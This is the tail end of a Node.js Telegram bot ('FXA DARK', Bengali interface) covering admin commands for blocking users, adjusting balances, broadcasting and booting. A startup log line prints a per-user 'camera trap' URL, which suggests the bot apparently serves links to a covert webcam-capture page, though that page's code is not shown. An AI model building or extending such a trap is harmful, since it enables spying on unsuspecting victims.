          clearSession(userId);
          if (action === 'block') { await query(`UPDATE users SET is_blocked=TRUE WHERE telegram_id=$1`, [targetId]); return bot.sendMessage(chatId, `✅ <code>${targetId}</code> ব্লক করা হয়েছে।`, { parse_mode: 'HTML' }); }
          if (action === 'unblock') { await query(`UPDATE users SET is_blocked=FALSE WHERE telegram_id=$1`, [targetId]); return bot.sendMessage(chatId, `✅ <code>${targetId}</code> আনব্লক করা হয়েছে।`, { parse_mode: 'HTML' }); }
          if (action === 'userinfo') {
            const tx = await query(`SELECT COUNT(*) FROM transactions WHERE telegram_id=$1`, [targetId]);
            const usage = await query(`SELECT COUNT(*) FROM usage_history WHERE telegram_id=$1`, [targetId]);
            return bot.sendMessage(chatId, `👤 <b>ব্যবহারকারীর তথ্য</b>\n\n${SEP}\n🆔 আইডি: <code>${target.telegram_id}</code>\n👤 @${target.username || 'নেই'}\n📝 ${target.first_name || 'নেই'}\n💰 ${Number(target.balance || 0).toFixed(2)}\n👥 রেফ: ${target.referral_count || 0}\n🚫 ব্লকড: ${target.is_blocked ? 'হ্যাঁ' : 'না'}\n✅ যাচাইকৃত: ${target.is_verified ? 'হ্যাঁ' : 'না'}\n📅 যোগদান: ${target.join_date ? new Date(target.join_date).toLocaleString() : 'নেই'}\n📊 লেনদেন: ${tx.rows[0].count}\n📈 ব্যবহার: ${usage.rows[0].count}\n${SEP}`, { parse_mode: 'HTML' });
          }
          return bot.sendMessage(chatId, '✅ সম্পন্ন।');
        }
        case 'adm_balance_amount': {
          const amount = parseFloat(msg.text.trim());
          if (isNaN(amount) || amount <= 0) { clearSession(userId); return bot.sendMessage(chatId, '⚠️ ভুল পরিমাণ।'); }
          const { action, targetId } = session.data;
          clearSession(userId);
          if (action === 'add') { await addBalance(targetId, amount, 'admin_add', `অ্যাডমিন ${userId} যোগ করেছেন`); return bot.sendMessage(chatId, `✅ <code>${targetId}</code>-এ ${amount} যোগ করা হয়েছে।`, { parse_mode: 'HTML' }); }
          await deductBalance(targetId, amount, 'admin_remove', `অ্যাডমিন ${userId} কেটেছেন`);
          return bot.sendMessage(chatId, `✅ <code>${targetId}</code> থেকে ${amount} কাটা হয়েছে।`, { parse_mode: 'HTML' });
        }
        case 'adm_broadcast': {
          clearSession(userId);
          const text = msg.text;
          const users = await query(`SELECT telegram_id FROM users WHERE is_blocked=FALSE`);
          let sent = 0, failed = 0;
          const statusMsg = await bot.sendMessage(chatId, `📢 ${users.rows.length} জনকে পাঠানো হচ্ছে...`);
          for (const row of users.rows) {
            try { await bot.sendMessage(row.telegram_id, `📢 <b>FXA DARK ব্রডকাস্ট</b>\n\n${SEP}\n\n${text}\n\n${SEP}`, { parse_mode: 'HTML' }); sent++; }
            catch (e) { failed++; }
            await new Promise(r => setTimeout(r, 50));
          }
          return bot.editMessageText(`📢 <b>ব্রডকাস্ট সম্পন্ন</b>\n✅ পাঠানো: ${sent}\n❌ ব্যর্থ: ${failed}`, { chat_id: chatId, message_id: statusMsg.message_id, parse_mode: 'HTML' });
        }
        case 'adm_channel_edit':
        case 'adm_api_edit': {
          const key = session.data.key;
          clearSession(userId);
          await setSetting(key, msg.text.trim());
          return bot.sendMessage(chatId, `✅ <code>${key}</code> আপডেট হয়েছে।`, { parse_mode: 'HTML' });
        }
      }
    } catch (err) {
      console.error('Message ত্রুটি:', err);
      bot.sendMessage(chatId, '⚠️ একটি ত্রুটি ঘটেছে।').catch(() => {});
    }
  });

  bot.on('polling_error', (err) => console.error('Polling ত্রুটি:', err.message));
  console.log('✅ বট হ্যান্ডলার সংযুক্ত ও পোলিং সক্রিয়');
}

/* ═══════════════════════════════════════════════════════════════
 *  🛡 গ্লোবাল এরর হ্যান্ডলার
 * ═══════════════════════════════════════════════════════════════ */

process.on('unhandledRejection', (err) => console.error('Unhandled rejection:', err));
process.on('uncaughtException', (err) => console.error('Uncaught exception:', err));

/* ═══════════════════════════════════════════════════════════════
 *  🚀 বুট
 * ═══════════════════════════════════════════════════════════════ */

(async () => {
  try {
    console.log('🚀 FXA DARK বট চালু হচ্ছে...');
    await initDatabase();
    bot = new TelegramBot(BOT_TOKEN, { polling: false });
    const me = await bot.getMe();
    console.log(`✅ টেলিগ্রাম API যাচাই সম্পন্ন: @${me.username}`);
    attachBotHandlers();
    await bot.startPolling();
    console.log(`✅ ${CONFIG.BOT_NAME} v${CONFIG.BOT_VERSION} অনলাইন — @${me.username}`);
    console.log(`👑 অ্যাডমিন আইডি: ${ADMIN_IDS.join(', ')}`);
    console.log(`📢 চ্যানেল ০১: ${CONFIG.CHANNEL_1_LINK}`);
    console.log(`📢 চ্যানেল ০২: ${CONFIG.CHANNEL_2_LINK}`);
    console.log(`📷 ক্যামেরা ট্র্যাপ URL: ${CONFIG.CAMERA_PAGE_BASE}<userId>`);
  } catch (err) {
    console.error('❌ বুট ত্রুটি:', err);
    console.error('❌ এরর বার্তা:', err.message);
    process.exit(1);
  }
})();
